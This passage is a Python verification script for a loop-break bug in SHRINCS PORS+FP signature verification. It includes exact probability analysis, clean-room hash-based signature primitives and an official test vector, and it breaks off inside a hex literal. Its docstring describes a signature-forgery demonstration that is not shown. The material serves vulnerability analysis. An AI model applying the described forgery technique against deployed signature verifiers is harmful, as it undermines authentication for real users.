#!/usr/bin/env python3
"""
Clean-room standalone verification for Family B PORS+FP premature loop-break bug.

Verifies three independent results using Python 3 stdlib only (no upstream code executed):
  Part A: Exact arbitrary-precision tree DP for SHRINCS-B/SHRINCS-L and SHRINCS-B32
          (cross-checked against exhaustive enumeration on small irregular trees).
  Part B: Live clean-room reconstruction of the committed official PASS vector
          PIN-R1-famB-rs tests/SHRINCS-L_pass.rsp (count = 0; CC0-1.0) and
          SHRINCS-B_pass.rsp (count = 0; CC0-1.0), proving:
            - SHRINCS-L count=0 has |A_true| = 92 > M_max = 91, breaks early at H = 23,
              hashes internal node(23, 0) into pors_pk, and passes buggy verification;
            - literal 9-pors.tex pors_pkFromSig overruns pors_sig by 16 bytes into
              layer-0 XMSS r[0..16] and rejects the official PASS vector.
  Part C: End-to-end clean-room demonstration WITH FND-002081 FIXED (identical PORS
          tree address in signing and verification):
            C1: Full SHRINCS-B WOTS+C (W=256, L=16, SWN=2040) keypair reuse from
                distinct break heights H=24 vs H=23 -> zero-secret-key WOTS+C forgery.
            C2: Complete clean-room SHRINCS KeyGen -> SignStateless x2 (FND-002081
                fixed) -> zero-secret-key EUF-CMA forgery on an unseen message ->
                VerifyStateless == True, plus verification that adding the
                `current_lvl == B - 1` guard eliminates the reuse completely.
"""

from __future__ import annotations

import hashlib
import itertools
import math
import struct
import time
from dataclasses import dataclass
from typing import Dict, List, Optional, Tuple


# ---------------------------------------------------------------------------
# Family B SHA-256 base-context & ADRS primitives (clean-room from spec/pins)
# ---------------------------------------------------------------------------

ADRS_SF_WOTS_HASH = 0x00
ADRS_SF_WOTS_PK = 0x01
ADRS_SF_TREE = 0x02
ADRS_SF_WOTS_GRIND = 0x03
ADRS_SF_H_MSG = 0x04
ADRS_SF_WOTS_PRF = 0x05
ADRS_PORS_HASH = 0x06
ADRS_PORS_TREE = 0x07
ADRS_PORS_PK = 0x08
ADRS_PORS_PRF = 0x09
ADRS_PORS_XOF = 0x0A
ADRS_SL_WOTS_HASH = 0x0B
ADRS_SL_WOTS_PK = 0x0C
ADRS_SL_TREE = 0x0D
ADRS_SL_WOTS_GRIND = 0x0E
ADRS_SL_H_MSG = 0x0F
ADRS_SL_WOTS_PRF = 0x10
ADRS_ROOT = 0x11


@dataclass(frozen=True)
class Params:
    name: str
    N: int
    R_LEN: int
    W: int
    L: int
    SWN: int
    HSL: int
    D: int
    T: int
    B: int
    K: int
    M_MAX: int
    MARGIN: int

    @property
    def H_PRIME(self) -> int:
        return self.HSL // self.D

    @property
    def WOTS_SIGN_LEN(self) -> int:
        return self.R_LEN + 4 + self.L * self.N

    @property
    def XMSS_SIGN_LEN(self) -> int:
        return self.WOTS_SIGN_LEN + self.H_PRIME * self.N

    @property
    def PORS_SIGN_LEN(self) -> int:
        return self.R_LEN + (self.K + self.M_MAX) * self.N

    @property
    def SL_SIZE(self) -> int:
        return self.N + self.PORS_SIGN_LEN + self.XMSS_SIGN_LEN * self.D

    @property
    def C(self) -> int:
        return 256 // self.B

    @property
    def XOF_OFFSET_BITS(self) -> int:
        num = (1 << self.B) * self.K
        ceil_div = (num + self.T - 1) // self.T
        return (ceil_div + self.MARGIN) * self.B + 16

    @property
    def XOF_BLOCK_IDX(self) -> int:
        return (self.XOF_OFFSET_BITS + 32 + 255) >> 8


SHRINCS_L = Params("SHRINCS-L", 16, 32, 4, 64, 140, 24, 2, 9245141, 24, 6, 91, 7)
SHRINCS_B = Params("SHRINCS-B", 16, 32, 256, 16, 2040, 24, 2, 9245141, 24, 6, 91, 7)
SHRINCS_B32 = Params("SHRINCS-B32", 16, 32, 256, 16, 2040, 32, 4, 109571, 17, 11, 111, 10)
DEMO_SCALED = Params("DEMO-SCALED", 16, 32, 256, 16, 2040, 4, 2, 21, 5, 3, 6, 2)


def make_base_ctx(pk_seed: bytes):
    h = hashlib.sha256()
    h.update(pk_seed)
    h.update(b"\x00" * 48)
    return h


def h16(base_ctx, *chunks: bytes) -> bytes:
    h = base_ctx.copy()
    for ch in chunks:
        h.update(ch)
    return h.digest()[:16]


def h32(base_ctx, *chunks: bytes) -> bytes:
    h = base_ctx.copy()
    for ch in chunks:
        h.update(ch)
    return h.digest()


def set_layer(adrs: bytearray, layer: int) -> None:
    adrs[0:4] = struct.pack(">I", layer)


def set_tree(adrs: bytearray, tree1: int, tree2: int) -> None:
    adrs[4:8] = struct.pack(">I", tree1)
    adrs[8:16] = struct.pack(">Q", tree2)


def set_type_clear(adrs: bytearray, ty: int) -> None:
    adrs[16:20] = struct.pack(">I", ty)
    adrs[20:32] = b"\x00" * 12


def set_kp(adrs: bytearray, kp: int) -> None:
    adrs[20:24] = struct.pack(">I", kp)


def set_chain(adrs: bytearray, ch: int) -> None:
    adrs[24:28] = struct.pack(">I", ch)


def set_hash(adrs: bytearray, hi: int) -> None:
    adrs[28:32] = struct.pack(">I", hi)


def set_height(adrs: bytearray, ht: int) -> None:
    adrs[24:28] = struct.pack(">I", ht)


def set_index(adrs: bytearray, idx: int) -> None:
    adrs[28:32] = struct.pack(">I", idx)


def extract_bits(buf: bytes, start_bit: int, nbits: int) -> int:
    res = 0
    for i in range(nbits):
        bit_idx = start_bit + i
        bit = (buf[bit_idx >> 3] >> (7 - (bit_idx & 7))) & 1
        res = (res << 1) | bit
    return res


def prf_msg(
    sk_prf: bytes,
    pk_seed: bytes,
    opt_rand: bytes,
    message: bytes,
    is_ctr: bool,
    ctr: int,
    mask_len: int,
) -> bytes:
    base = hashlib.sha256()
    base.update(sk_prf)
    base.update(pk_seed)
    base.update(opt_rand)
    if is_ctr:
        base.update(struct.pack(">I", ctr))
    base.update(message)
    out = bytearray()
    i = 0
    while len(out) < mask_len:
        c = base.copy()
        c.update(struct.pack(">I", i))
        out.extend(c.digest())
        i += 1
    return bytes(out[:mask_len])


def pors_msg_to_indices(
    p: Params, digest32: bytes, adrs: bytearray, base_ctx
) -> Tuple[List[int], bytes]:
    set_type_clear(adrs, ADRS_PORS_XOF)
    ctx = base_ctx.copy()
    ctx.update(adrs)
    ctx.update(digest32)

    xof_out = bytearray()
    indices: List[int] = []
    blk = 0
    while True:
        c = ctx.copy()
        c.update(struct.pack(">I", blk))
        block = c.digest()
        if blk < p.XOF_BLOCK_IDX:
            xof_out.extend(block)
        for i in range(p.C):
            if len(indices) == p.K:
                break
            cand = extract_bits(block, i * p.B, p.B)
            if cand < p.T and cand not in indices:
                indices.append(cand)
        if blk >= p.XOF_BLOCK_IDX and len(indices) == p.K:
            indices.sort()
            return indices, bytes(xof_out)
        blk += 1


def parse_idx(p: Params, xof: bytes) -> Tuple[List[int], List[int]]:
    idx = extract_bits(xof, p.XOF_OFFSET_BITS, p.HSL)
    tree_idx = [0] * p.D
    leaf_idx = [0] * p.D
    mask = (1 << p.H_PRIME) - 1
    for layer in range(p.D):
        leaf_idx[layer] = idx & mask
        idx >>= p.H_PRIME
        tree_idx[layer] = idx
    return tree_idx, leaf_idx


def pors_octopus_eval(
    T: int, B: int, indices: List[int], early_break: bool
) -> Tuple[List[Tuple[int, int]], int]:
    """
    Run Family B pors_octopus without early M_MAX cutoff so we observe exact |A|
    and exact termination height H (where H = B means full root reached).
    """
    s = T - (1 << (B - 1))
    I: List[Tuple[int, int]] = []
    P: List[Tuple[int, int]] = []
    A: List[Tuple[int, int]] = []

    for idx in indices:
        if idx < 2 * s:
            I.append((0, idx))
        else:
            P.append((1, idx - s))

    term_h = B
    for cur_lvl in range(B):
        P_next: List[Tuple[int, int]] = []
        i = 0
        while i < len(I):
            lvl, idx = I[i]
            sib = idx ^ 1
            if i + 1 < len(I) and I[i + 1][1] == sib:
                i += 2
            else:
                A.append((cur_lvl, sib))
                i += 1
            P_next.append((cur_lvl + 1, idx >> 1))
        I = P_next + P
        P = []
        if early_break and len(I) == 1 and I[0][1] == 0:
            term_h = cur_lvl + 1
            break
    return A, term_h


# ---------------------------------------------------------------------------
# Part A: Exact Arbitrary-Precision Tree DP for PORS+FP Octopus + Early Break
# ---------------------------------------------------------------------------

def merge_dp(
    left: List[Dict[int, int]], right: List[Dict[int, int]], K: int
) -> List[Dict[int, int]]:
    """
    Combine two child subtree DP tables into parent DP table.
    dp[j][m] = number of j-leaf subsets in this subtree needing m internal auth nodes.
    """
    res: List[Dict[int, int]] = [dict() for _ in range(K + 1)]
    res[0][0] = 1

    # Left active, right empty: right child becomes 1 sibling auth node (+1)
    for j in range(1, K + 1):
        for m, cnt in left[j].items():
            res[j][m + 1] = res[j].get(m + 1, 0) + cnt

    # Right active, left empty: left child becomes 1 sibling auth node (+1)
    for j in range(1, K + 1):
        for m, cnt in right[j].items():
            res[j][m + 1] = res[j].get(m + 1, 0) + cnt

    # Both active: children pair directly (+0 auth nodes)
    for jl in range(1, K):
        if not left[jl]:
            continue
        for jr in range(1, K - jl + 1):
            if not right[jr]:
                continue
            jt = jl + jr
            target = res[jt]
            for ml, cl in left[jl].items():
                for mr, cr in right[jr].items():
                    mt = ml + mr
                    target[mt] = target.get(mt, 0) + cl * cr
    return res


def exact_pors_dp(T: int, B: int, K: int, M_max: int) -> dict:
    """
    Compute exact integer counts for every break height H in 1..B and octopus
    auth-path length |A_bug|, |A_true| in a left-filled tree of T leaves.
    """
    s = T - (1 << (B - 1))
    assert 0 < s <= (1 << (B - 1))

    # Leaf DP at level 0 (1 leaf)
    leaf_dp: List[Dict[int, int]] = [dict() for _ in range(K + 1)]
    leaf_dp[0][0] = 1
    leaf_dp[1][0] = 1

    # Perfect binary tree DP of height d (2^d leaves): perfect[d]
    perfect: List[List[Dict[int, int]]] = [leaf_dp]
    for _ in range(B):
        perfect.append(merge_dp(perfect[-1], perfect[-1], K))

    # Memoize subtree DP by (height h, level-1 start index lo, level-1 count cnt)
    # Note: every node at height h>=1 covers 2^(h-1) level-1 slots [lo, lo + 2^(h-1)).
    # Slots < s are height-1 subtrees (2 leaves, perfect[1]); slots >= s are leaves (perfect[0]).
    def subtree_dp(h: int, lo: int) -> List[Dict[int, int]]:
        span = 1 << (h - 1)
        hi = lo + span
        if hi <= s:
            return perfect[h]
        if lo >= s:
            return perfect[h - 1]
        # Boundary node containing s (at most one per height!)
        mid = lo + (span >> 1)
        return merge_dp(subtree_dp(h - 1, lo), subtree_dp(h - 1, mid), K)

    # Compute DP for every leftmost spine node (H, 0) for H = 1..B
    spine: Dict[int, Dict[int, int]] = {}
    for H in range(1, B + 1):
        spine[H] = subtree_dp(H, 0)[K]

    total_subsets = math.comb(T, K)
    assert sum(spine[B].values()) == total_subsets

    # ExactBreak[H][m_bug]: subsets breaking at height H with |A_bug| = m_bug
    exact_break: Dict[int, Dict[int, int]] = {}
    for H in range(1, B + 1):
        cur = spine[H]
        prev = spine[H - 1] if H > 1 else {}
        dist_h: Dict[int, int] = {}
        for m, cnt in cur.items():
            # Subsets that already collapsed at <= H-1 had cost m-1 inside (H-1,0)
            already = prev.get(m - 1, 0)
            rem = cnt - already
            assert rem >= 0
            if rem > 0:
                dist_h[m] = rem
        exact_break[H] = dist_h

    # Cross-check exact identity: regrouping ExactBreak by m_true = m_bug + (B - H)
    # MUST reproduce spine[B] (the true root octopus length distribution) identically!
    rebuilt_true: Dict[int, int] = {}
    for H, d in exact_break.items():
        for m_bug, cnt in d.items():
            m_true = m_bug + (B - H)
            rebuilt_true[m_true] = rebuilt_true.get(m_true, 0) + cnt
    assert rebuilt_true == spine[B], "DP identity check failed!"
    assert sum(rebuilt_true.values()) == total_subsets

    # Aggregate statistics
    true_acc = sum(cnt for m, cnt in spine[B].items() if m <= M_max)
    bug_acc_by_H: Dict[int, int] = {}
    false_acc_total = 0  # |A_bug| <= M_max AND |A_true| > M_max
    spec_oob_total = 0   # |A_bug| == M_max AND H < B (literal 9-pors.tex OOB read!)
    for H in range(1, B + 1):
        acc_h = 0
        for m_bug, cnt in exact_break[H].items():
            if m_bug <= M_max:
                acc_h += cnt
                if m_bug + (B - H) > M_max:
                    false_acc_total += cnt
                if m_bug == M_max and H < B:
                    spec_oob_total += cnt
        if acc_h > 0:
            bug_acc_by_H[H] = acc_h

    bug_acc = sum(bug_acc_by_H.values())
    early_acc = sum(cnt for H, cnt in bug_acc_by_H.items() if H < B)
    same_h_prob = sum((cnt / bug_acc) ** 2 for cnt in bug_acc_by_H.values())
    diff_h_prob = 1.0 - same_h_prob

    return {
        "T": T,
        "B": B,
        "K": K,
        "M_max": M_max,
        "s": s,
        "total_subsets": total_subsets,
        "true_acc": true_acc,
        "bug_acc": bug_acc,
        "early_acc": early_acc,
        "false_acc_total": false_acc_total,
        "spec_oob_total": spec_oob_total,
        "bug_acc_by_H": bug_acc_by_H,
        "exact_break": exact_break,
        "true_dist": spine[B],
        "p_true": true_acc / total_subsets,
        "p_bug": bug_acc / total_subsets,
        "early_rate": early_acc / bug_acc,
        "false_acc_rate": false_acc_total / bug_acc,
        "spec_oob_rate": spec_oob_total / bug_acc,
        "diff_h_prob": diff_h_prob,
    }


def verify_dp_bruteforce(T: int, B: int, K: int, M_max: int) -> None:
    dp = exact_pors_dp(T, B, K, M_max)
    bf_break: Dict[int, Dict[int, int]] = {H: {} for H in range(1, B + 1)}
    bf_true: Dict[int, int] = {}
    for comb in itertools.combinations(range(T), K):
        lst = list(comb)
        a_bug, h_bug = pors_octopus_eval(T, B, lst, early_break=True)
        a_true, _ = pors_octopus_eval(T, B, lst, early_break=False)
        assert len(a_true) == len(a_bug) + (B - h_bug)
        bf_break[h_bug][len(a_bug)] = bf_break[h_bug].get(len(a_bug), 0) + 1
        bf_true[len(a_true)] = bf_true.get(len(a_true), 0) + 1
    assert bf_true == dp["true_dist"]
    for H in range(1, B + 1):
        assert bf_break[H] == dp["exact_break"][H]


# ---------------------------------------------------------------------------
# WOTS+C, XMSS, and PORS+FP clean-room implementation
# ---------------------------------------------------------------------------

def base_w(p: Params, msg: bytes) -> List[int]:
    w_log = p.W.bit_length() - 1
    w_mod = p.W - 1
    out = [0] * p.L
    in_idx = 0
    bits = 0
    total = 0
    for i in range(p.L):
        if bits == 0:
            total = msg[in_idx]
            in_idx += 1
            bits = 8
        bits -= w_log
        out[i] = (total >> bits) & w_mod
    return out


def wots_chain(
    val: bytes, start: int, steps: int, base_ctx, adrs: bytearray
) -> bytes:
    cur = val
    for i in range(start, start + steps):
        set_hash(adrs, i)
        cur = h16(base_ctx, adrs, cur)
    return cur


def wots_sk_i(sk_seed: bytes, base_ctx, adrs: bytearray, kp: int, chain_i: int) -> bytes:
    set_type_clear(adrs, ADRS_SL_WOTS_PRF)
    set_kp(adrs, kp)
    set_chain(adrs, chain_i)
    return h16(base_ctx, adrs, sk_seed)


def wots_pk_gen(p: Params, sk_seed: bytes, base_ctx, adrs: bytearray, kp: int) -> bytes:
    pk_nodes = bytearray()
    for i in range(p.L):
        sk_i = wots_sk_i(sk_seed, base_ctx, adrs, kp, i)
        set_type_clear(adrs, ADRS_SL_WOTS_HASH)
        set_kp(adrs, kp)
        set_chain(adrs, i)
        pk_nodes.extend(wots_chain(sk_i, 0, p.W - 1, base_ctx, adrs))
    set_type_clear(adrs, ADRS_SL_WOTS_PK)
    set_kp(adrs, kp)
    return h16(base_ctx, adrs, bytes(pk_nodes))


def wots_digest(
    p: Params, msg16: bytes, base_ctx, ctr: int, adrs: bytearray, kp: int
) -> Optional[List[int]]:
    set_type_clear(adrs, ADRS_SL_WOTS_GRIND)
    set_kp(adrs, kp)
    res = h16(base_ctx, adrs, msg16, struct.pack(">I", ctr))
    digits = base_w(p, res)
    return digits if sum(digits) == p.SWN else None


def wots_grind(
    p: Params, msg16: bytes, base_ctx, adrs: bytearray, kp: int
) -> Tuple[int, List[int]]:
    set_type_clear(adrs, ADRS_SL_WOTS_GRIND)
    set_kp(adrs, kp)
    prefix = base_ctx.copy()
    prefix.update(adrs)
    prefix.update(msg16)
    ctr = 0
    while True:
        c = prefix.copy()
        c.update(struct.pack(">I", ctr))
        res = c.digest()[:16]
        digits = base_w(p, res)
        if sum(digits) == p.SWN:
            return ctr, digits
        ctr += 1


def wots_sign_internal(
    p: Params,
    msg16: bytes,
    sk_seed: bytes,
    sk_prf: bytes,
    pk_seed: bytes,
    base_ctx,
    adrs: bytearray,
    kp: int,
) -> Tuple[bytes, int, List[int]]:
    r = prf_msg(sk_prf, pk_seed, pk_seed, msg16, False, 0, p.R_LEN)
    ctr, digits = wots_grind(p, msg16, base_ctx, adrs, kp)
    sig = bytearray(r)
    sig.extend(struct.pack(">I", ctr))
    for i, d in enumerate(digits):
        sk_i = wots_sk_i(sk_seed, base_ctx, adrs, kp, i)
        set_type_clear(adrs, ADRS_SL_WOTS_HASH)
        set_kp(adrs, kp)
        set_chain(adrs, i)
        sig.extend(wots_chain(sk_i, 0, d, base_ctx, adrs))
    return bytes(sig), ctr, digits


def wots_pk_from_sig_internal(
    p: Params, wots_sig: bytes, msg16: bytes, base_ctx, adrs: bytearray, kp: int
) -> Optional[bytes]:
    ctr = struct.unpack(">I", wots_sig[p.R_LEN : p.R_LEN + 4])[0]
    digits = wots_digest(p, msg16, base_ctx, ctr, adrs, kp)
    if digits is None:
        return None
    offset = p.R_LEN + 4
    pk_nodes = bytearray()
    for i, d in enumerate(digits):
        set_type_clear(adrs, ADRS_SL_WOTS_HASH)
        set_kp(adrs, kp)
        set_chain(adrs, i)
        sig_i = wots_sig[offset : offset + p.N]
        offset += p.N
        pk_nodes.extend(wots_chain(sig_i, d, (p.W - 1) - d, base_ctx, adrs))
    set_type_clear(adrs, ADRS_SL_WOTS_PK)
    set_kp(adrs, kp)
    return h16(base_ctx, adrs, bytes(pk_nodes))


def xmss_sign_with_root(
    p: Params,
    msg16: bytes,
    sk_seed: bytes,
    sk_prf: bytes,
    pk_seed: bytes,
    base_ctx,
    adrs: bytearray,
    idx: int,
) -> Tuple[bytes, bytes]:
    wots_sig, _, _ = wots_sign_internal(p, msg16, sk_seed, sk_prf, pk_seed, base_ctx, adrs, idx)
    cur = [wots_pk_gen(p, sk_seed, base_ctx, adrs, leaf) for leaf in range(1 << p.H_PRIME)]
    auth = bytearray()
    for lvl in range(p.H_PRIME):
        sib = (idx >> lvl) ^ 1
        auth.extend(cur[sib])
        nxt = []
        for j in range(len(cur) // 2):
            set_type_clear(adrs, ADRS_SL_TREE)
            set_height(adrs, lvl + 1)
            set_index(adrs, j)
            nxt.append(h16(base_ctx, adrs, cur[2 * j], cur[2 * j + 1]))
        cur = nxt
    return wots_sig + bytes(auth), cur[0]


def xmss_pk_from_sig(
    p: Params,
    wots_sig: bytes,
    auth: bytes,
    msg16: bytes,
    base_ctx,
    adrs: bytearray,
    idx: int,
) -> Optional[bytes]:
    node = wots_pk_from_sig_internal(p, wots_sig, msg16, base_ctx, adrs, idx)
    if node is None:
        return None
    cur_idx = idx
    for i in range(p.H_PRIME):
        set_type_clear(adrs, ADRS_SL_TREE)
        set_height(adrs, i + 1)
        set_index(adrs, cur_idx >> 1)
        sib = auth[i * p.N : (i + 1) * p.N]
        if (cur_idx & 1) == 0:
            node = h16(base_ctx, adrs, node, sib)
        else:
            node = h16(base_ctx, adrs, sib, node)
        cur_idx >>= 1
    return node


def pors_sk_gen(sk_seed: bytes, base_ctx, adrs: bytearray, leaf_idx: int) -> bytes:
    set_type_clear(adrs, ADRS_PORS_PRF)
    set_kp(adrs, 0)
    set_index(adrs, leaf_idx)
    return h16(base_ctx, adrs, sk_seed)


def pors_treehash(
    p: Params, sk_seed: bytes, base_ctx, adrs: bytearray, target_h: int, idx: int
) -> bytes:
    s = p.T - (1 << (p.B - 1))
    if target_h == 0:
        sk = pors_sk_gen(sk_seed, base_ctx, adrs, idx)
        set_type_clear(adrs, ADRS_PORS_HASH)
        set_kp(adrs, 0)
        set_height(adrs, 0)
        set_index(adrs, idx)
        return h16(base_ctx, adrs, sk)
    if target_h == 1 and idx >= s:
        leaf_idx = s + idx
        sk = pors_sk_gen(sk_seed, base_ctx, adrs, leaf_idx)
        set_type_clear(adrs, ADRS_PORS_HASH)
        set_kp(adrs, 0)
        set_height(adrs, 0)
        set_index(adrs, leaf_idx)
        return h16(base_ctx, adrs, sk)
    left = pors_treehash(p, sk_seed, base_ctx, adrs, target_h - 1, 2 * idx)
    right = pors_treehash(p, sk_seed, base_ctx, adrs, target_h - 1, 2 * idx + 1)
    set_type_clear(adrs, ADRS_PORS_TREE)
    set_kp(adrs, 0)
    set_height(adrs, target_h)
    set_index(adrs, idx)
    return h16(base_ctx, adrs, left, right)


def pors_pk_from_sig(
    p: Params,
    sig_buf: bytes,
    indices: List[int],
    base_ctx,
    adrs: bytearray,
    early_break: bool,
) -> Tuple[bytes, bytes, int, int]:
    """
    Returns (pors_pk, root_node, break_height, final_offset).
    Raises IndexError if sig_buf is too short (as happens in literal 9-pors.tex
    when |A_bug| == M_MAX and H < B on a PORS_SIGN_LEN-bounded slice).
    """
    offset = p.R_LEN
    s = p.T - (1 << (p.B - 1))
    I: List[Tuple[int, int, bytes]] = []
    P: List[Tuple[int, int, bytes]] = []

    for k_idx in indices:
        sk_i = sig_buf[offset : offset + p.N]
        if len(sk_i) < p.N:
            raise IndexError(f"OOB reading sk_i at offset {offset}")
        offset += p.N
        set_type_clear(adrs, ADRS_PORS_HASH)
        set_kp(adrs, 0)
        set_height(adrs, 0)
        set_index(adrs, k_idx)
        val = h16(base_ctx, adrs, sk_i)
        if k_idx < 2 * s:
            I.append((0, k_idx, val))
        else:
            P.append((1, k_idx - s, val))

    term_h = p.B
    for cur_lvl in range(p.B):
        paired = [False] * len(I)
        for i in range(len(I)):
            if i + 1 < len(I) and I[i + 1][1] == (I[i][1] ^ 1):
                paired[i] = True
                paired[i + 1] = True
        P_next: List[Tuple[int, int, bytes]] = []
        for i in range(len(I)):
            _, idx, val = I[i]
            if paired[i] and (idx & 1) == 0:
                continue
            set_type_clear(adrs, ADRS_PORS_TREE)
            set_kp(adrs, 0)
            set_height(adrs, cur_lvl + 1)
            set_index(adrs, idx >> 1)
            if paired[i]:
                parent_val = h16(base_ctx, adrs, I[i - 1][2], val)
            else:
                auth_val = sig_buf[offset : offset + p.N]
                if len(auth_val) < p.N:
                    raise IndexError(
                        f"OOB reading auth node at cur_lvl={cur_lvl}, offset={offset}, buf_len={len(sig_buf)}"
                    )
                offset += p.N
                if (idx & 1) == 0:
                    parent_val = h16(base_ctx, adrs, val, auth_val)
                else:
                    parent_val = h16(base_ctx, adrs, auth_val, val)
            P_next.append((cur_lvl + 1, idx >> 1, parent_val))
        I = P_next + P
        P = []
        if early_break and len(I) == 1 and I[0][1] == 0:
            term_h = cur_lvl + 1
            break

    root_node = I[0][2]
    set_type_clear(adrs, ADRS_PORS_PK)
    pors_pk = h16(base_ctx, adrs, root_node)
    return pors_pk, root_node, term_h, offset


# ---------------------------------------------------------------------------
# Official committed PASS vector: PIN-R1-famB-rs tests/SHRINCS-L_pass.rsp count=0
# Upstream: XuJiandong/shrincs-rs @ f597f7990635e626f0d550fd2ef45decfc6fb2c6
# Blob SHA: b98a9054782e43c4a1d7a3f63614677654105034 (CC0-1.0)
# ---------------------------------------------------------------------------

SHRINCS_L_VEC0_MSG = bytes.fromhex(
    "2c2ca74108b189f9f9537ba1447ba89abdcd6b38633b25b19732e213429c88d3d9"
)
SHRINCS_L_VEC0_PK = bytes.fromhex(
    "9999d3ab4cba6ffa70ff43a3d5ea5ef81c48deda2597a87efbd9a55a56b03854"
)
SHRINCS_L_VEC0_SIG = bytes.fromhex(
    "ce558ab948c4e4d460e3592d1fa3cfcd732dea20c80e54b706daf96bd157a17c"
    "fa9da962f00be3a77f584b7fcd2b1eaccd1e63fc97bca2213174a4c186234919"
    "ca722992f192d89cc8c424c2469c345e5999969cd4f042a63405d281afffc239"
    "a982caa553a586c36d0ef608cb3d8ff95618c6a91e726db97ae32d35b6914f71"
    "2923174dd1bd59f02a46fdb35fcd702241a371ffbcbcf79f1e296bd4fb5f07f8"
    "8c547de5409b36be2f9eb8ca90cf195c30c82ea87f42f895b936e8975572488a"
    "b5e315a88235f1159e0d86ca3a399ad08082c0f7240603af1d8062eb5b5b8740"
    "664d3d861eb31a2dc466925360911fdb7572f6c649c8201c1c18525ae8fffe12"
    "70b18999361c6bc0c11ed53017505ff3e0aeead8c780578c84a96b15c54571f6"
    "74616df56b8bbf021b423e24f90c228767338d3dac419e0edf7618f3d18b285f"
    "91c22a8b0e4a9109a57a979027db5d1aa11340459fa4e43958fd5432bdcdc0bb"
    "ed223a065c5755167b7565f0af967895c2d428139a18d63c92b9eb1d46567b08"
    "d0ee66a132d0b2a34983da0d8dccbe788a33291fb92ea732973e6208aba93678"
    "71682e04622d0633dc1591be0e1a2a5c0a7b9e026e57ab144050734d0bf11bfe"
    "cca079ff2af05d31e42cd69ae6b6d6aea660f81aafd4a247f749a61f8cc1daa8"
    "7d53aea4b40b8ba299bed8adfab8f1ef6ad3b2c3158dd35d794a91f93210f6e0"
    "182803b7b0a70fd441f3eb2ff473dd8f3379816587e4b6fd0bb13682a28f311c"
    "4b1532d053aa3689ffdfc9b6363b042a8650835115cb9fe8f14c23e9979e7f33"
    "5f467a64a26d0457579362ac3b94ba71db0d43cebb2c1541a786bb81cc85bc73"
    "307276ca158b64973a5a51745e5afb186c2b16644b5d7416395c5917d3797b06"
    "8a1954b43613dca1b48ae769b2692fdda623c95a71c65a3c19b491b29469a858"
    "0c7e8aec90b5d62801c5e2f45acdedbbb06bfccb3631983840068f9fe6c2c5d8"
    "d4a00b2069836520fb994ad3d8aba91f217654f8bb3b9df74dcded69e39c8f17"
    "262cfe727a472629fb1143b91428bea35875cd3c7397c9eb0f0885266568b437"
    "8a580a001113a2171b8b166a3e94fc49b2a0a02d23919484251cc8bfc4dcb09b"
    "12f1b8c610dc51bab8e4b52508019af964ecf02bdd2893fa4fb1cf1c26426123"
    "5eee22fb98b9da548bffa89af132b0821d6455fa8834c542e057acde70390e3a"
    "976e00109af8a8dc165b4623e994715e2ba90e56dcabd9eae2866177a4973df9"
    "819cc929a8320e17460199e345fe04ce40ce51387e46f96fd6727f4c1719b1b4"
    "f43efbdf33f1306f5e5f9a394195d4e6463537d765c6e43e9fdd5d95f7aecdc3"
    "a51f9dc132c60eb2bc0a39b15fa58d5118b4af37d174d5fa28afa429b7ebd583"
    "de9c0b6b882067cd2b7d1b2568758c283db276053598c777be443d8ae5d0ed7c"
    "cb359bdf8857e931f9f9c2c2daa20ebeb92adaa8c3e914c8a0cd17454dedcd90"
    "9e7da75b20eeba0e9356684599b926194f77afa3bbfaec98f430a784bb76d48d"
    "d8ad402375177b9ebb5769d0e887658d0b682982f4c11c2d2dd916ae1b3d1125"
    "8979211f5bea4902c68cd178ee368b2ba544b9f213ad8e3de72679731af07fbd"
    "df6cdc8246a4aedc9fa8c0f2f2b00179360140609947bd7e47ffd13a953b42a0"
    "3a0caba8e1722c1f5513dba433a6bcf018d8b8a4ad9c285dea2123723e7c74c8"
    "9e9281321f52ad17fc65edeeed4c275b1485d334ffa975d167547dcd04e4f18c"
    "8da6934b733e213fda7d2ca218277fdda97ef1d6ff04184d7f1aeeb22a44ac18"
    "a817896f76e45408c32809ad40a44f3b88076baa6d261ef4f4f314374f8340fb"
    "7d88799593e84b5a6ff10d55f54993d5d5a52f8d927eb857925b4f070ef3f708"
    "aa70e975e1c4c386790814cf44b784d65df33fb03fabb81ec4b7faabe74dc85e"
    "17a66fcf98981d4f692e286664517c59e00e81f1c2bcc22746c14cd792788547"
    "7be505cdf80aab44c9d669f200be634cfb5beb46b45bf39cc8d60cd6844fbbdb"
    "a90e42fd423a1de80879e120c620ec83b419d285183e779a88626b0bbfb76ebe"
    "bd04cd1cb43647cc4783f82e8266662bfe2683db72e3841e5992e1b819910aa4"
    "3ff6d78204aaad35fa61e2e73ab47b909c26ec67b8f37de1b761ff68721d68cd"
    "aa5ad10a04af2fceca7d99ec8b0766142ef50d5cb2d6d309e74e1ff36ac288be"
    "c54148b228e0bda35f3c905d5a7fd8ad71f7ddc48d2c8f18bcc1ab4dfcdb26c4"
    "6069ebabdd9d630d6327d4b716ad2cc0d2f450b4397a722419c8c6b6959a12dc"
    "0008323fcf65bedc3453f2f4f1b920949d009abaa1ac04c7fb81508ba27f1169"
    "a8057740f0b0764f518279acc541c1011b47a0d6d949f714a0b7e0aabd3326a5"
    "fe29346e0adeefca2c520514d2cfd1dd8f6ff932f376123caaf7cb38ba3ccea1"
    "8727dc73479ecdf6fa75a027f99052250a21c80da501cf7f913869b764f09c9b"
    "015d4e11e9cbbce9a00801dda325c2251f2321a7b9634631b07a0695792faac8"
    "a10051686f21e9d1598275ea7074ad9c9c3c2ba20827b5552b9bdc7d2b9ed69c"
    "0b759bd0779d864b8e2f5000d30fc7bee986376ee6155d599b6f31fe438d161d"
    "b5b66aeaece1bb146e99b99c8afb7c8016be1baee4b239deef0a9ad7c6cc0b2e"
    "3196ffea115f4206d05c8c9d58ae0dbe60929d050a1fc0ba9ae705fe94acebaa"
    "3c6f1124a6259881c0d9fe666d84611558df32a7bbc18d19fa6a804b1c6fe13b"
    "7d5fbd9e9e26f72a7d1c95e1f67b85ad0f3420e84579c5f2d5b2772c401e6d2c"
    "9b2baee224caac9c7f010de12b53b06882211a068132b672d158bfceee631bed"
    "4f9560227d015336c906e922ea4cd7638a97fbd776ddbd9dfff23651bf962144"
    "d03cb084513dd367b4131d9266622a68a488ae4a8b12075b4b111deed953babd"
    "ebabea47b390da1d96d45c8c702a0e3ca8133fbbc7990e6179355b83e1c438db"
    "5fce5e9af5e687a28308e57e516f0acbbae21d3e8565b0a6f5c969d367a599f1"
    "f0e89574b43fa01519526272418e396d8fcf33e4e13eec51ff857907a473f696"
    "8ec37c99213598677dc16b04006d845eb24046cd7aaa01589047565b8c43a856"
